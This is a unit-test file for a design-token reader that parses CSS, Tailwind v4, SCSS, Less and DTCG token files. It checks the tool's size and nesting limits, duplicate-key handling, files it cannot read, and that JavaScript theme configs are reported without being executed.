  assert.equal(r.defs['elevation/eight'], '0 0 0 #000000, 0 0 0 #000000, 0 0 #000000');
  assert.match(why(r, '--shadow-nine'), /more than 8 are not followed/);
  assert.match(why(r, '--triple'), /filled in is over 1000 characters/);
});

const stops = (r, what) => {
  assert.equal(r.status, 6, r.stderr);
  assert.match(r.stderr, what);
  assert.match(r.stderr, /not a pass/);
  assert.equal(r.code.complete, false);
  assert.equal(r.defs, null, 'a read that was stopped hands capture-figma nothing');
};
test('the declaration bound: 20000 are read, the next one stops the read, and the result is not a pass', () => {
  const lines = (n) => [':root {', ...Array.from({ length: n }, (_, i) => `--color-d${i}:#010101;`), '}'];
  const at = run({ 'many.css': lines(20000) });
  ok(at);
  assert.equal(at.code.counts.entries, 20000);
  const over = run({ 'many.css': lines(20001), 'zz-after.css': [':root { --color-after: #020202; }'] });
  stops(over, /stopped at the limit: 20000 declarations were read and the next one is at many\.css:20002/);
  assert.deepEqual(over.code.limits.declarationsStopped, { file: 'many.css', line: 20002 });
  assert.equal(over.code.counts.entries, 20000);
  assert.equal(over.code.counts.filesRead, 1, 'no file is read after the stop');
  const unclosed = run({ 'open.css': [`@theme {\n${'--color-a:#fff;\n'.repeat(60000)}`] });
  stops(unclosed, /stopped at the limit: 20000 declarations/);
});

test('the nesting bound: 32 blocks deep is read, deeper is not, in a stylesheet and in a token file', () => {
  const nest = (n) => [`${'a{'.repeat(n)}--color-x:#010101;${'}'.repeat(n)}`, ':root { --color-ok: #00aa00; }'];
  const at = run({ 'n.css': nest(32) });
  ok(at);
  assert.equal(at.code.complete, true);
  assert.equal(names(at.code).length, 2);
  const over = run({ 'n.css': nest(33) });
  stops(over, /stopped at the limit: nesting over 32 deep is not read: "n\.css"/);
  assert.deepEqual(over.code.limits.tooDeep, [{ file: 'n.css', line: 1 }]);
  assert.deepEqual(names(over.code), ['--color-ok']);
  const rule = run({ 'rule.css': ['a{--a:1;'.repeat(20000)] });
  stops(rule, /nesting over 32 deep/);
  assert.deepEqual(rule.code.limits.tooDeep, [{ file: 'rule.css', line: 1 }], 'a file is named once, however deep it goes');
  const group = (n) => [`${'{"g":'.repeat(n)}{"$value":"#010101"}${'}'.repeat(n)}`];
  const tokenAt = run({ 'd.tokens.json': group(32) });
  assert.equal(tokenAt.code.complete, true);
  assert.equal(tokenAt.code.counts.entries, 1);
  stops(run({ 'd.tokens.json': group(33), 'ok.css': [':root { --color-ok: #00aa00; }'] }), /nesting over 32 deep is not read: "d\.tokens\.json"/);
  stops(run({ 'd.tokens.json': group(3000), 'ok.css': [':root { --color-ok: #00aa00; }'] }), /nesting over 32 deep/);
});

test('a token file nested deep is set aside before anything follows its nesting: 900 KB, 150,000 deep, ends in a second or two', () => {
  const okCss = { 'ok.css': [':root { --color-ok: #00aa00; }'] };
  // valid JSON, and the same text left open: neither is parsed, neither is walked
  for (const text of [`${'{"a":'.repeat(150000)}1${'}'.repeat(150000)}`, '{"a":'.repeat(150000), `${'['.repeat(450000)}${']'.repeat(450000)}`]) {
    const started = Date.now();
    const huge = run({ 'd.tokens.json': [text], ...okCss });
    const took = Date.now() - started;
    stops(huge, /stopped at the limit: nesting over 32 deep is not read: "d\.tokens\.json"/);
    assert.ok(took < 2000, `${text.length} bytes took ${took} ms`);
    assert.deepEqual(huge.code.limits.tooDeep, [{ file: 'd.tokens.json', line: 1 }]);
    assert.deepEqual(huge.code.notRead, [], 'named once, as too deep');
    assert.deepEqual(names(huge.code), ['--color-ok']);
    assert.equal(huge.stderr.split('d.tokens.json').length, 2, `the file is named in one line of the message: ${huge.stderr.slice(0, 300)}`);
  }
  // the line is the one on which the 34th bracket opens: the top level and 32 names under it are read
  const lines = run({ 'd.tokens.json': [`${Array.from({ length: 40 }, () => '{"g":').join('\n')}1${'}'.repeat(40)}`], ...okCss });
  assert.deepEqual(lines.code.limits.tooDeep, [{ file: 'd.tokens.json', line: 34 }]);
  // nothing of a file that is too deep is read, the tokens above the deep part included
  const mixed = run({ 'd.tokens.json': [`{"color":{"top":{"$value":"#010101"}},"deep":${'{"g":'.repeat(40)}1${'}'.repeat(40)}}`], ...okCss });
  assert.deepEqual(names(mixed.code), ['--color-ok']);
  // a bracket inside a string is text, and an escaped quote does not end the string
  const quoted = run({ 'd.tokens.json': [JSON.stringify({ color: { a: { $value: '#010101', $description: `${'{['.repeat(100)} \\" ${'{'.repeat(100)}` } } })] });
  ok(quoted);
  assert.equal(quoted.code.complete, true);
  // depth is what is open at once: forty groups side by side are two deep
  const flat = run({ 'd.tokens.json': [JSON.stringify({ color: Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`c${i}`, { $value: '#010101' }])) })] });
  assert.equal(flat.code.complete, true);
  assert.equal(flat.code.counts.entries, 40);
  // what a $value holds counts as nesting too: a list 31 deep under two names is a value that is not read, one deeper is too deep
  const composite = (n) => [`{"a":{"$value":${'['.repeat(n)}1${']'.repeat(n)}},"color":{"b":{"$value":"#020202"}}}`];
  const under = run({ 'd.tokens.json': composite(31) });
  assert.deepEqual(under.code.limits.tooDeep, []);
  assert.match(under.code.notRead[0].what, /a: a composite \$value is not read/);
  stops(run({ 'd.tokens.json': composite(32), ...okCss }), /nesting over 32 deep is not read: "d\.tokens\.json"/);
  // a file that is not JSON and not deep is still named as that
  assert.deepEqual(run({ 'd.tokens.json': ['{"a":'.repeat(5)], ...okCss }).code.notRead, [{ file: 'd.tokens.json', what: 'could not be parsed as JSON' }]);
});

test('a token file with long names over many leaves is read in time that grows with its size: no path over the name bound is kept or built', () => {
  // levels of groups whose keys are long, and many leaves under the last: 104 KB and 306 KB
  const long = (levels, keyLength, leaves) => {
    const inner = Array.from({ length: leaves }, (_, i) => `"l${i}":{"$value":"#010101"}`).join(',');
    return `${Array.from({ length: levels }, (_, i) => `{"${String.fromCharCode(97 + i).repeat(keyLength)}":`).join('')}{${inner}}${'}'.repeat(levels)}`;
  };
  for (const [levels, keyLength, leaves] of [[16, 3000, 2000], [16, 10000, 5000]]) {
    const started = Date.now();
    const r = run({ 'd.tokens.json': [long(levels, keyLength, leaves)], 'ok.css': [':root { --color-ok: #00aa00; }'] });
    const took = Date.now() - started;
    ok(r);
    assert.ok(took < 2000, `${levels} levels of ${keyLength}, ${leaves} leaves took ${took} ms`);
    assert.equal(r.code.notRead.length, leaves, 'every leaf is named as not read');
    assert.deepEqual(r.code.notRead[0], { file: 'd.tokens.json', what: `${'a'.repeat(60)}…: a name over 100 characters is not read` });
    assert.ok(r.bytes.length < 200 * leaves, `the bundle holds the head of a name, not the name: ${r.bytes.length} bytes`);
    assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  }
  // a name of 100 characters still has its line, and one of 101 is set aside by its head
  const edge = run({ 'd.tokens.json': ['{', `"color": { "${'q'.repeat(94)}": { "$value": "#060606" },`, `"${'p'.repeat(95)}": { "$value": "#050505" } } }`] });
  ok(edge);
  assert.equal(entry(edge, `color.${'q'.repeat(94)}`).line, 2);
  assert.deepEqual(edge.code.notRead, [{ file: 'd.tokens.json', what: `color.${'p'.repeat(54)}…: a name over 100 characters is not read` }]);
});

test('a key written twice in a token file: JSON keeps one of the two, so its name is not settled and nothing of it is carried', () => {
  const okToken = '"ok": { "$value": "#00aa00" }';
  const twice = (r, name, line) => {
    assert.deepEqual(r.code.notRead.filter((n) => /written twice/.test(n.what)).map((n) => [n.line, n.what.replace(/:.*$/, '')]), [[line, name]], JSON.stringify(r.code.notRead));
  };
  // the evaluator's file: the last value was carried without a word
  const brand = run({ 'a.tokens.json': ['{ "color": {', '  "brand": { "$value": "#111111" },', '  "brand": { "$value": "#222222" },', `  ${okToken}`, '} }'] });
  ok(brand);
  assert.deepEqual(brand.defs, { 'color/light/ok': '#00aa00' });
  twice(brand, 'color.brand', 3);
  assert.match(why(brand, 'color.brand'), /written twice in the file \(line 3\)/);
  // the same value twice is not seen as the same: the first is not seen at all
  const same = run({ 'a.tokens.json': [`{ "color": { "brand": { "$value": "#111111" }, "brand": { "$value": "#111111" }, ${okToken} } }`] });
  assert.deepEqual(same.defs, { 'color/light/ok': '#00aa00' });
  // another token file that declares the name once does not settle it
  const beside = run({ 'a.tokens.json': [`{ "color": { "brand": { "$value": "#111111" }, "brand": { "$value": "#222222" }, ${okToken} } }`], 'b.tokens.json': ['{ "color": { "brand": { "$value": "#111111" } } }'] });
  assert.deepEqual(beside.defs, { 'color/light/ok': '#00aa00' });
  assert.match(beside.code.entries.find((e) => e.file === 'b.tokens.json').notMapped.reason, /not settled/);
  // a key that is the same once its escapes are read
  const escaped = run({ 'a.tokens.json': [`{ "color": { "brand": { "$value": "#111111" }, "br\\u0061nd": { "$value": "#222222" }, ${okToken} } }`] });
  assert.deepEqual(escaped.defs, { 'color/light/ok': '#00aa00' });
  // a group written twice: what the first held is not seen, and nothing under the name is carried
  const group = run({ 'a.tokens.json': ['{ "color": { "a": { "$value": "#111111" } },', `  "color": { "b": { "$value": "#222222" } }, "colors": { ${okToken} } }`] });
  assert.deepEqual(group.defs, { 'color/light/ok': '#00aa00' });
  twice(group, 'color', 2);
  assert.match(why(group, 'color.b'), /written twice in the file \(line 2\)/);
  // $value twice in one token, and $type twice in a group, are the same doubt
  const value = run({ 'a.tokens.json': [`{ "color": { "brand": { "$value": "#111111", "$value": "#222222" }, ${okToken} } }`] });
  assert.deepEqual(value.defs, { 'color/light/ok': '#00aa00' });
  twice(value, 'color.brand', 1);
  const type = run({ 'a.tokens.json': [`{ "x": { "$type": "color", "$type": "dimension", "brand": { "$value": "#111111" } }, "color": { ${okToken} } }`] });
  assert.deepEqual(type.defs, { 'color/light/ok': '#00aa00' });
  twice(type, 'x', 1);
  // and inside a $value that is an object
  const inner = run({ 'a.tokens.json': [`{ "spacing": { "a": { "$value": { "value": 4, "value": 8, "unit": "px" } } }, "color": { ${okToken} } }`] });
  assert.deepEqual(inner.defs, { 'color/light/ok': '#00aa00' });
  twice(inner, 'spacing.a', 1);
  // the same key in two objects is two names, and a key equal to a text inside a value is nothing
  const apart = run({ 'a.tokens.json': ['{ "color": { "a": { "x": { "$value": "#111111", "$description": "x" } }, "b": { "x": { "$value": "#222222" } } } }'] });
  ok(apart);
  assert.deepEqual(apart.defs, { 'color/light/a-x': '#111111', 'color/light/b-x': '#222222' });
  assert.deepEqual(apart.code.notRead, []);
});

test('the file-count bound: the walk stops in sorted order, says so, and the result is not a pass', () => {
  const tree = Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`f${String(i).padStart(2, '0')}.css`, [`:root { --color-f${i}: #111111; }`]]));
  const r = run(tree, { args: ['--max-files', '3'] });
  stops(r, /stopped at the limit: the walk ended at --max-files 3/);
  assert.equal(r.code.limits.walkStopped, true);
  assert.deepEqual(names(r.code), ['--color-f0', '--color-f1', '--color-f2'], 'the first three in sorted order, on any file system');
});

test('the file-size bound: a token file over it is named and not read, and the result is not a pass', () => {
  const r = run({ 'a.css': [':root { --color-a: #111111; }'], ...TREES.plainCss }, { args: ['--max-bytes', '100'] });
  stops(r, /stopped at the limit: 1 token file\(s\) over --max-bytes 100: "src\/tokens\.css"/);
  assert.deepEqual(r.code.limits.overSize, ['src/tokens.css']);
  assert.deepEqual(r.code.notRead.map((n) => [n.file, n.what]), [['src/tokens.css', 'over the size limit (286 bytes, --max-bytes 100)']]);
  assert.deepEqual(names(r.code), ['--color-a']);
  ok(run(TREES.plainCss, { args: ['--max-bytes', '286'] }));   // a file of exactly the limit is read
});

test('a script or a page over the size limit is not searched, and is named', () => {
  const big = `export const theme = createTheme({});\n${'// pad\n'.repeat(200)}`;
  const r = run({ 'src/big.ts': [big], 'src/big.html': [`<style>:root { --color-a: #111111; }</style>${'<p></p>'.repeat(300)}`], 'src/small.ts': ['export default createTheme({});'], 'tokens.css': [':root { --color-ok: #00aa00; }'] }, { args: ['--max-bytes', '1000'] });
  ok(r);
  assert.deepEqual(r.code.limits.notSearched, ['src/big.html', 'src/big.ts']);
  assert.deepEqual(r.code.presentNotRead, [{ file: 'src/small.ts', line: 1, what: 'createTheme() call' }]);
  assert.match(r.stdout, /2 script\(s\) or page\(s\) over --max-bytes not searched/);
});

test('within the bounds the bundle says it is complete and states every limit it was read under', () => {
  const r = run(TREES.plainCss);
  ok(r);
  assert.equal(r.code.complete, true);
  assert.deepEqual(r.code.limits, { maxFiles: 20000, maxBytes: 1048576, maxDeclarations: 20000, maxDepth: 32, maxHops: 16, maxReferences: 8, maxName: 100, maxValue: 1000, maxScope: 200,
    walkStopped: false, declarationsStopped: null, overSize: [], tooDeep: [], notSearched: [] });
});

test('a file or a folder that cannot be opened is named, is not counted as read, and the result is not a pass', { skip: AS_ROOT }, () => {
  const tree = { 'a.css': [':root { --color-a: #111111; }'], 'b.css': [':root { --color-b: #222222; }'], 'closed/c.css': [':root { --color-c: #333333; }'], 'src/x.ts': ['export default 1;'] };
  const file = run(tree, { before: (dir) => chmodSync(path.join(dir, 'b.css'), 0o000), then: (dir) => chmodSync(path.join(dir, 'b.css'), 0o644) });
  stops(file, /could not be opened: 1 file\(s\) or folder\(s\): "b\.css"/);
  assert.doesNotMatch(file.stderr, /stopped at the limit/);
  assert.deepEqual(file.code.walk.unreadable, ['b.css']);
  assert.equal(file.code.counts.filesRead, 2);
  const folder = run(tree, { before: (dir) => chmodSync(path.join(dir, 'closed'), 0o000), then: (dir) => chmodSync(path.join(dir, 'closed'), 0o755) });
  stops(folder, /could not be opened: 1 file\(s\) or folder\(s\): "closed"/);
  assert.deepEqual(folder.code.walk.unreadable, ['closed']);
  const script = run(tree, { before: (dir) => chmodSync(path.join(dir, 'src/x.ts'), 0o000), then: (dir) => chmodSync(path.join(dir, 'src/x.ts'), 0o644) });
  stops(script, /could not be opened/);
});

// ---------------------------------------------------------------- Tailwind v4, SCSS, Less, DTCG
test('a rule nested in :root is a component scope, not the root', () => {
  const r = run({ 'n.css': [':root {', '  --color-outer: #111111;', '  .panel {', '    --color-inner: #222222;', '  }', '}'] });
  ok(r);
  assert.deepEqual(rows(r.code, 'n.css'), [
    { name: '--color-outer', line: 2, scope: ':root', value: '#111111', tier: 'measured', key: 'color/light/outer' },
    { name: '--color-inner', line: 4, scope: ':root .panel', value: null, tier: null, key: null },
  ]);
});

test('only colours are held per scheme: a radius declared again in a dark scope is kept and neither carried nor a conflict', () => {
  const r = run({ 'd.css': [':root {', '  --radius-control: 8px;', '}', '.dark {', '  --radius-control: 4px;', '}'] });
  ok(r);
  assert.deepEqual(r.defs, { 'radius/control': '8px' });
  assert.deepEqual(r.code.conflicts, []);
  const dark = r.code.entries.find((e) => e.scope === '.dark');
  assert.equal(dark.value, '4px');
  assert.equal(dark.notMapped.why, 'scope');
});

test('a url() is carried whole, quoted or not; a line comment is one in a preprocessor and not in plain CSS', () => {
  const r = run({
    'u.css': [':root {', '  --icon: url(https://example.test/*/a.png);', '  --logo: url("https://example.test/b.png");', '  // note; --color-after: #123456;', '  --pic: url("x);--color-fake: #111111");', '}'],
    'u.scss': ['// see { below', '$color-first: #111111;', ':root {', '  --logo2: url(https://example.test/a.png);', '  // note; --color-hidden: #999999;', '  --color-last: #222222;', '}'],
  });
  ok(r);
  assert.deepEqual(rows(r.code, 'u.css').map((e) => [e.name, e.line, e.value]), [['--icon', 2, 'url(https://example.test/*/a.png)'], ['--logo', 3, 'url("https://example.test/b.png")'], ['--color-after', 4, '#123456'], ['--pic', 5, 'url("x);--color-fake: #111111")']]);
  assert.deepEqual(rows(r.code, 'u.scss').map((e) => [e.name, e.line, e.scope, e.value]), [
    ['$color-first', 2, 'top level', '#111111'], ['--logo2', 4, ':root', 'url(https://example.test/a.png)'], ['--color-last', 6, ':root', '#222222'],
  ]);
  assert.deepEqual(r.code.notRead, []);
});

test('a byte-order mark at the top of a file does not turn :root into a component scope, nor a token file into bad JSON', () => {
  const mark = String.fromCharCode(0xFEFF);
  const r = run({ 'bom.css': [`${mark}:root {`, '  --color-a: #111111;', '}'], 'bom.tokens.json': [`${mark}{`, '  "color": { "b": { "$value": "#222222" } }', '}'] });
  ok(r);
  assert.deepEqual(rows(r.code, 'bom.css'), [{ name: '--color-a', line: 2, scope: ':root', value: '#111111', tier: 'measured', key: 'color/light/a' }]);
  assert.deepEqual(rows(r.code, 'bom.tokens.json'), [{ name: 'color.b', line: 2, scope: 'color', value: '#222222', tier: 'measured', key: 'color/light/b' }]);
  assert.deepEqual(r.code.notRead, []);
});

test('Tailwind v4: @theme blocks are root scopes, @layer is seen through, and an alias to a :root variable is derived', () => {
  const r = run(TREES.tailwind4);
  ok(r);
  assert.deepEqual(rows(r.code, 'src/app.css'), [
    { name: '--color-brand-500', line: 3, scope: '@theme', value: 'oklch(0.62 0.19 255)', tier: 'measured', key: 'color/light/brand-500' },
    { name: '--radius-card', line: 4, scope: '@theme', value: '12px', tier: 'measured', key: 'radius/card' },
    { name: '--ease-snappy', line: 5, scope: '@theme', value: 'cubic-bezier(0.2, 0, 0, 1)', tier: 'measured', key: 'easing/snappy' },
    { name: '--font-display', line: 6, scope: '@theme', value: '"Satoshi", sans-serif', tier: 'measured', key: null },
    { name: '--breakpoint-wide', line: 7, scope: '@theme', value: '90rem', tier: 'measured', key: null },
    { name: '--background', line: 12, scope: '@layer base :root', value: 'oklch(1 0 0)', tier: 'measured', key: 'color/light/background' },
    { name: '--background', line: 15, scope: '@layer base .dark', value: 'oklch(0.14 0 0)', tier: 'measured', key: 'color/dark/background' },
    { name: '--color-background', line: 19, scope: '@theme inline', value: 'oklch(1 0 0)', tier: 'derived', key: 'color/light/background' },
  ]);
  assert.deepEqual(r.code.conflicts, [], 'two names that reach one slot with one value are not a conflict');
  assert.equal(r.defs['color/light/background'], 'oklch(1 0 0)');
  assert.equal(r.defs['color/dark/background'], 'oklch(0.14 0 0)');
  assert.deepEqual(r.code.darkNotCarried, [], 'the dark scheme holds the slot itself, through the name the alias points at');
  assert.deepEqual(r.code.notRead.map((n) => [n.line, n.what.replace(/:.*$/, '')]), [[8, '--color-*']], 'a name that is not a plain name is said, not dropped');
});

test('SCSS: a top-level variable is read when it is a plain value or one reference; nothing is evaluated, and what is not read is named with its line', () => {
  const r = run(TREES.scss);
  ok(r);
  const f = 'styles/_variables.scss';
  assert.deepEqual(rows(r.code, f), [
    { name: '$color-primary', line: 2, scope: 'top level', value: '#0f5132', tier: 'measured', key: 'color/light/primary' },
    { name: '$color-accent', line: 3, scope: 'top level', value: '#0f5132', tier: 'derived', key: 'color/light/accent' },
    { name: '$radius-control', line: 4, scope: 'top level', value: '8px', tier: 'measured', key: 'radius/control' },
    { name: '$color-hover', line: 5, scope: 'top level', value: 'darken($color-primary, 10%)', tier: 'measured', key: null },
    { name: '$breakpoints', line: 6, scope: 'top level', value: '( md: 768px, lg: 1024px )', tier: 'measured', key: null },
    { name: '$space-2', line: 10, scope: 'top level', value: '4px * 2', tier: 'measured', key: null },
    { name: '$label', line: 11, scope: 'top level', value: '"x: #{$radius-control}"', tier: 'measured', key: null },
    { name: '--color-surface', line: 20, scope: ':root', value: '#fafafa', tier: 'measured', key: 'color/light/surface' },
    { name: '--color-brand', line: 21, scope: ':root', value: null, tier: null, key: null },
  ]);
  assert.deepEqual(entry(r, '$color-accent').chain, [{ name: '$color-primary', file: f, line: 2, scope: 'top level' }]);
  assert.equal(entry(r, '$radius-control').raw, '8px !default');
  for (const name of ['$color-hover', '$space-2']) assert.match(why(r, name), /a preprocessor expression is not evaluated/);
  assert.deepEqual(r.code.notRead.map((n) => [n.file, n.line]), [[f, 12], [f, 16], [f, 21]]);
  const what = r.code.notRead.map((n) => n.what);
  assert.match(what[0], /@mixin tokens.*1 declaration/);
  assert.match(what[1], /\$local-pad.*inside a block/);
  assert.match(what[2], /--color-brand.*interpolation/);
});

test('SCSS reads - and _ in a name as one character, so two spellings are one name', () => {
  const r = run({ 'v.scss': ['$spacing_a-b: 4px;', '$spacing-ref: $spacing-a_b;', '$c-x: #111111;', '$c_x: #222222;', '$color-y: $c-x;'] });
  ok(r);
  assert.equal(r.defs['spacing/spacing-ref'], '4px');
  assert.match(why(r, '$color-y'), /\$c-x declared 2 times with different values/);
});

test('what a preprocessor would evaluate is never carried as written: a colour function over a colour, arithmetic, a division, a Sass variable in a custom property', () => {
  const r = run({ 'p.scss': [
    '$color-black50: rgba(black, 0.5);', '$shadow-raised: 0 2px 4px*2 rgba(0,0,0,.2);', '$shadow-div: 0 0 4px/2 red;', '$radius-sum: $radius-a + 1;', '$radius-half: 8px/2;',
    ':root {', '  --shadow-s: $shadow-raised;', '  --color-ok: #00aa00;', '}', '@include tokens;', '$größe: 1px;', '$color-interp: #{$a};',
  ], 'p.less': ['@color-veil: rgba(#000, 0.5);', '@radius-esc: ~"4px";', '@@indirect: 1px;', '$color-not-less: #111111;', ':root {', '  --radius-x: @radius-esc;', '}', '@detached: {', '  --color-in: #111111;', '}'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.deepEqual(r.code.unclassified.map((u) => u.name), ['@color-veil', '@radius-esc', '$color-black50', '$shadow-raised', '$shadow-div', '$radius-sum', '$radius-half', '--shadow-s', '$color-interp']);
  assert.deepEqual(r.code.notRead.map((n) => [n.file, n.line, n.what.replace(/:.*$/, '')]), [['p.less', 3, '@@indirect'], ['p.less', 6, '--radius-x'], ['p.less', 8, 'detached ruleset @detached'], ['p.scss', 10, '@include tokens'], ['p.scss', 11, '$größe']]);
  assert.equal(entry(r, '$color-not-less'), undefined, 'a $name in a Less file is not a variable');
  assert.equal(entry(r, '--radius-x').status, 'not-read');
});

test('Less: the same for @name variables, and a rule that only looks like one is left alone', () => {
  const r = run(TREES.less);
  ok(r);
  const f = 'theme/variables.less';
  assert.deepEqual(rows(r.code, f), [
    { name: '@color-primary', line: 2, scope: 'top level', value: '#0f5132', tier: 'measured', key: 'color/light/primary' },
    { name: '@color-link', line: 3, scope: 'top level', value: '#0f5132', tier: 'derived', key: 'color/light/link' },
    { name: '@color-hover', line: 4, scope: 'top level', value: 'darken(@color-primary, 10%)', tier: 'measured', key: null },
    { name: '@radius-control', line: 5, scope: 'top level', value: '6px', tier: 'measured', key: 'radius/control' },
  ]);
  assert.deepEqual(r.code.notRead.map((n) => [n.line, n.what.replace(/:.*$/, '')]), [[7, 'mixin .rounded(@r']]);
});

test('a DTCG token file: values by path with their line, an alias across files, a number, a composite named as not read', () => {
  const r = run({ ...TREES.dtcg, 'design/other.tokens.json': ['{', '  "z": { "modal": { "$value": 10 } },', `  "color": { "link"${' '.repeat(50)}: { "$value": "{palette.green}" } }`, '}'] });
  ok(r);
  const f = 'design/brand.tokens.json';
  assert.deepEqual(rows(r.code, f), [
    { name: 'color.light.background', line: 5, scope: 'color.light', value: '#F7F6F3', tier: 'measured', key: 'color/light/background' },
    { name: 'color.light.accent', line: 6, scope: 'color.light', value: '#0f5132', tier: 'derived', key: 'color/light/accent' },
    { name: 'color.dark.background', line: 9, scope: 'color.dark', value: '#171613', tier: 'measured', key: 'color/dark/background' },
    { name: 'palette.green', line: 13, scope: 'palette', value: '#0f5132', tier: 'measured', key: 'color/light/palette-green' },
    { name: 'radius.control', line: 16, scope: 'radius', value: '8px', tier: 'measured', key: 'radius/control' },
    { name: 'spacing.md', line: 19, scope: 'spacing', value: '16px', tier: 'measured', key: 'spacing/spacing-md' },
    { name: 'shadow.raised', line: 22, scope: 'shadow', value: null, tier: null, key: null },
    { name: 'color-broken', line: 24, scope: 'top level', value: null, tier: null, key: null },
  ]);
  assert.deepEqual(rows(r.code, 'design/other.tokens.json'), [
    { name: 'z.modal', line: 2, scope: 'z', value: '10', tier: 'measured', key: 'z-index/modal' },
    { name: 'color.link', line: 3, scope: 'color', value: '#0f5132', tier: 'derived', key: 'color/light/link' },
  ]);
  assert.deepEqual(entry(r, 'color.link').chain, [{ name: 'palette.green', file: f, line: 13, scope: 'palette' }]);
  assert.deepEqual(r.code.notRead.map((n) => [n.file, n.line]), [[f, 22]]);
  assert.match(r.code.notRead[0].what, /shadow\.raised.*composite/);
  assert.deepEqual(r.code.unresolved.map((u) => [u.name, u.reference]), [['color-broken', 'palette.missing']]);
});

test('a token path: a scheme is read only as color.light.<slot> and color.dark.<slot>; a light or dark segment anywhere else is listed, not guessed', () => {
  const r = run({ 'm.tokens.json': ['{"color":{"primary":{"light":{"$value":"#111111"},"main":{"$value":"#222222"},"dark":{"$value":"#333333"}}},"brand":{"dark":{"x":{"$value":"#444444"}}},"colour":{"dark":{"y":{"$value":"#555555"}}},"colors":{"dark":{"$value":"#666666"}}}'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/dark/y': '#555555', 'color/light/primary-main': '#222222' });
  assert.deepEqual(r.code.unclassified.map((u) => u.name), ['brand.dark.x', 'color.primary.dark', 'color.primary.light', 'colors.dark']);
  for (const u of r.code.unclassified) assert.match(u.reason, /a scheme or a shade/);
  assert.deepEqual(r.code.entries.map((e) => e.scopeKind), ['light', 'light', 'light', 'light', 'light', 'dark']);
});

// ---------------------------------------------------------------- what is not read
test('a JavaScript or TypeScript theme config is named as present and not read, with its path and the line of the call', () => {
  const r = run({ ...TREES.plainCss, 'tailwind.config.ts': ['export default {};'], 'panda.config.mjs': ['export default {};'], 'src/theme/index.ts': ["import { createTheme } from '@mui/material';", '', 'export default createTheme({ palette: {} });'] });
  ok(r);
  assert.deepEqual(r.code.presentNotRead, [
    { file: 'panda.config.mjs', what: 'theme config by its name' },
    { file: 'src/theme/index.ts', line: 3, what: 'createTheme() call' },
    { file: 'tailwind.config.ts', what: 'theme config by its name' },
  ]);
});

test('only JavaScript configs: exit 6, each one named, a bundle that carries nothing, and nothing in the tree was run', () => {
  const r = run(TREES.jsConfigOnly, { then: (dir) => existsSync(path.join(dir, 'EXECUTED')) });
  assert.equal(r.status, 6, r.stderr);
  assert.equal(r.defs, null, 'nothing was read, so nothing is handed on');
  assert.equal(r.code.counts.entries, 0);
  for (const f of ['tailwind.config.js', 'src/theme.ts', 'src/App.tsx']) assert.ok(r.stderr.includes(JSON.stringify(f)), `${f} is not named: ${r.stderr}`);
  assert.match(r.stderr, /no declared token/);
  assert.equal(r.extra, false, 'the config in the tree was executed');
});

test('files that are not read are named, not passed over: indented Sass, a json file named like a token file, a token file with no $value', () => {
  const r = run({
    'a.sass': ['$color-a: #111111'], 'tokens.json': ['{"color":{"a":{"$value":"#111111"}}}'], 'brand.tokens': ['{"color":{"b":{"$value":"#222222"}}}'], 'data.json': ['{"color":{"c":{"$value":"#333333"}}}'],
    'old.tokens.json': ['{"color":{"brand":{"value":"#aabbcc","type":"color"}}}'], 'list.tokens.json': ['[1, 2]'], 'bad.tokens.json': ['{'], 'UPPER.CSS': [':root { --color-ok: #00aa00; }'],
  });
  ok(r);
  assert.deepEqual(names(r.code), ['--color-ok'], 'an upper-case extension is read; a json file is a token file only by its name');
  assert.deepEqual(r.code.notRead, [
    { file: 'a.sass', what: 'indented Sass syntax' },
    { file: 'bad.tokens.json', what: 'could not be parsed as JSON' },
    { file: 'list.tokens.json', what: 'not a token file: the top level is not an object' },
    { file: 'old.tokens.json', what: 'no $value in it: not in the Design Tokens Community Group shape (an older `value` key is not read)' },
  ]);
  assert.deepEqual(r.code.presentNotRead, [
    { file: 'brand.tokens', what: 'named like a token file: only *.tokens.json is read' },
    { file: 'tokens.json', what: 'named like a token file: only *.tokens.json is read' },
  ]);
});

test('a declaration that is not one plain name and one value is said, never dropped: a block as a value, a name with other characters, an empty value', () => {
  const r = run({ 'o.css': [':root {', '  --blob: {"a": 1; "b": {}};', '  --color-after: #111111;', '  --größe: 4px;', '  --color\\:esc: #222222;', '  --color-empty: ;', '  --color-last: #333333;', '}'] });
  ok(r);
  assert.deepEqual(r.code.entries.map((e) => [e.name, e.line, e.scope, e.status]), [['--blob', 2, ':root', 'resolved'], ['--color-after', 3, ':root', 'resolved'], ['--color-empty', 6, ':root', 'not-read'], ['--color-last', 7, ':root', 'resolved']]);
  assert.equal(entry(r, '--blob').value, '{"a": 1; "b": {}}');
  assert.deepEqual(r.code.unclassified.map((u) => u.name), ['--blob']);
  assert.deepEqual(r.code.notRead.map((n) => [n.line, n.what.replace(/:.*$/, '')]), [[4, '--größe'], [5, '--color\\'], [6, '--color-empty']]);
  assert.deepEqual(r.defs, { 'color/light/after': '#111111', 'color/light/last': '#333333' });
});

// Found on real work: of the roots that gave nothing, close to a third keep their tokens in a
// <style> block of a page. The reader does not read pages; it has to say that this is what it saw.
const PAGE = ['<!doctype html>', '<html>', '<head>', '<style>', '  :root { --color-page: #ffffff; }', '</style>', '</head>', '<body><style>p { margin: 0; }</style></body>', '</html>'];
const IN_PAGE = 'custom properties inside a <style> block are not read: only .css, .scss, .less and *.tokens.json files are';
test('custom properties inside a <style> block of a page are named as not read, with the line of the block', () => {
  const alone = run({ 'index.html': PAGE, 'plain.html': ['<html><body><style>p { margin: 0; }</style></body></html>'], 'App.vue': ['<template><p/></template>', '<style scoped>', '.a { --color-local: #000000; }', '</style>'], 'Card.svelte': ['<style>', ':root { --color-s: #000000; }', '</style>'],
    'two.html': ['<style>p { margin: 0; }</style>', '<style>', ':root { --color-z: #000000; }', '</style>'] });
  assert.equal(alone.status, 6);
  assert.deepEqual(alone.code.notRead.find((n) => n.file === 'two.html'), { file: 'two.html', line: 2, what: IN_PAGE }, 'the block that holds them is the one named, not the first');
  assert.equal(alone.defs, null);
  assert.match(alone.stderr, /not read: "App\.vue", "Card\.svelte", "index\.html"/);
  assert.doesNotMatch(alone.stderr, /plain\.html/);
  const beside = run({ 'index.html': PAGE, 'tokens.css': [':root { --color-ok: #00aa00; }'] });
  ok(beside);
  assert.deepEqual(beside.code.notRead, [{ file: 'index.html', line: 4, what: IN_PAGE }]);
